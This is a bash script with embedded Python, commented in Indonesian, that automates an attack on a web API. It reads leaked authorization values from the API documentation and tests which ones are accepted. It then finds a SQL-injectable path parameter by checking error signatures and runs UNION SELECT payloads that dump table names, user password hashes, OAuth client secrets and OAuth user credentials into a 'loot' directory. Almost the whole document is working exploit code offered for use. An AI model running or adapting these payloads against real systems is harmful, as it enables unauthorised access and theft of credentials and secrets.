#!/usr/bin/env bash
# api_discover.sh <base-url> [param] — dokumentasi API -> kredensial -> endpoint -> SQLi path -> dump
set -u
U=${1:?base-url}; U=${U%/}
L=${WY_LOOT:-/tmp/wy/loot}; mkdir -p "$L"; F="$L/$(date +%H%M%S)-api_discover"
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=$(curl -gsk -m 20 -A "$UA" -o "$F.docs.json" -w '%{http_code}' "$U/docs/api_data.json")
[ "$C" = 200 ] || { echo "tanpa dokumentasi ($C)"; exit 1; }
echo "docs: $F.docs.json"

python3 - "$F.docs.json" > "$F.plan.txt" <<'PY'
import json, re, sys
d = json.loads(open(sys.argv[1]).read())
auths, eps = set(), []
for a in d:
    u = a.get("url", "")
    for m in re.finditer(r'\{auth_type\}', u):
        pass
    eps.append((a.get("type", "GET").upper(), u, a.get("name", "")))
    hdr = ((a.get("header") or {}).get("fields") or {}).get("Header") or []
    for f in hdr:
        for v in f.get("allowedValues") or []:
            v = v.strip('"')
            auths.add(v)
print("AUTH\t" + "|".join(sorted(auths)))
for t, u, n in eps:
    print("EP\t%s\t%s\t%s" % (t, u, n))
PY
grep '^AUTH' "$F.plan.txt" | cut -f2- | tr '|' '\n' > "$F.auths.txt"
echo "auth ditemukan: $(wc -l < "$F.auths.txt")"
grep '^EP' "$F.plan.txt" | wc -l | xargs echo "endpoint:"

i=0
GOOD=""
while IFS= read -r a; do
  [ -n "$a" ] || continue
  i=$((i+1))
  C=$(curl -gsk -m 15 -A "$UA" -H "Authorization: $a" -o "$F.auth$i.out" -w '%{http_code}' "$U/basic_authentication/api/users")
  [ "$C" = 401 ] && C=$(curl -gsk -m 15 -A "$UA" -H "Authorization: $a" -o "$F.auth$i.out" -w '%{http_code}' "$U/jwt/api/users")
  echo "AUTH_TES $C prefix=$(echo "$a" | cut -d' ' -f1)"
  if [ "$C" = 200 ]; then GOOD="$a"; fi
done < "$F.auths.txt"
if [ -z "$GOOD" ]; then echo "tidak ada auth yang tembus"; exit 1; fi
echo "auth pakai: $(echo "$GOOD" | cut -c1-30)..."

python3 - "$U" "$GOOD" "$F.plan.txt" "$F.sqli.out" <<'PY'
import json, re, sys, urllib.parse, urllib.request

base, auth, plan, outp = sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4]
lines = open(plan).read().splitlines()
eps = [l.split("\t")[1:] for l in lines if l.startswith("EP\t")]
UA = "Mozilla/5.0 (X11; Linux x86_64) Chrome/131.0.0.0 Safari/537.36"

def get(url):
    req = urllib.request.Request(url, headers={"Authorization": auth, "User-Agent": UA})
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, str(e)

SIG = re.compile(r'SQL syntax|PDOException|mysql_fetch|ORA-0|PostgreSQL.*ERROR|SQLite3::|unclosed quotation', re.I)

def first_ep(ph):
    for t, u, n in eps:
        if t == "GET" and "{" in u and ph in u:
            return u
    return None

print("EP placeholder kandidat:")
for t, u, n in eps:
    if t == "GET" and "{" in u:
        print(" ", u)

PREFIX = "basic_authentication" if auth.startswith("Basic") else "jwt"
vuln = None
for t, u, n in eps:
    if t != "GET" or "{" not in u.replace("{auth_type}", ""):
        continue
    m = re.search(r'\{(?!auth_type)[^}]+\}', u)
    if not m:
        continue
    path = u.replace("{auth_type}", PREFIX)
    path = path.replace(m.group(0), "x'")
    url = base + "/" + path.lstrip("/")
    code, body = get(url)
    if SIG.search(body):
        print(f"Sqli terdeteksi: {u} -> {code} {body[:200]!r}")
        vuln = (u, m.group(0))
        break

if not vuln:
    print("tidak ada SQLi di path")
    sys.exit(0)

u, ph = vuln
path = u.replace("{auth_type}", PREFIX)
def q(payload):
    p = path.replace(ph, payload)
    return get(base + "/" + p.lstrip("/"))

queries = [
    ("version", "x' UNION SELECT 1,version(),database(),user(),5,6-- -"),
    ("tables", "x' UNION SELECT 1,2,CAST(group_concat(table_name) AS CHAR),4,5,6 FROM information_schema.tables WHERE table_schema=database()-- -"),
    ("user_table", "x' UNION SELECT 1,2,CAST(group_concat(table_name) AS CHAR),4,5,6 FROM information_schema.tables WHERE table_schema=database() AND table_name LIKE '%user%'-- -"),
    ("user_cols", "x' UNION SELECT 1,2,CAST(group_concat(column_name) AS CHAR),4,5,6 FROM information_schema.columns WHERE table_schema=database() AND table_name='users'-- -"),
    ("pw_hash", "x' UNION SELECT user_id,username,email,password,5,6 FROM users LIMIT 1-- -"),
    ("oauth_client", "x' UNION SELECT 1,2,CAST(concat(client_id,':',client_secret) AS CHAR),4,5,6 FROM oauth_clients LIMIT 1-- -"),
    ("oauth_users", "x' UNION SELECT 1,CAST(username AS CHAR),CAST(password AS CHAR),4,5,6 FROM oauth_users LIMIT 1-- -"),
]
out = []
for nama, pay in queries:
    c, b = q(urllib.parse.quote(pay, safe=""))
    print(f"--- {nama}: {c} {b[:400]}")
    out.append(f"--- {nama}: {c}\n{b}\n")
open(outp, "w").write("\n".join(out))
PY
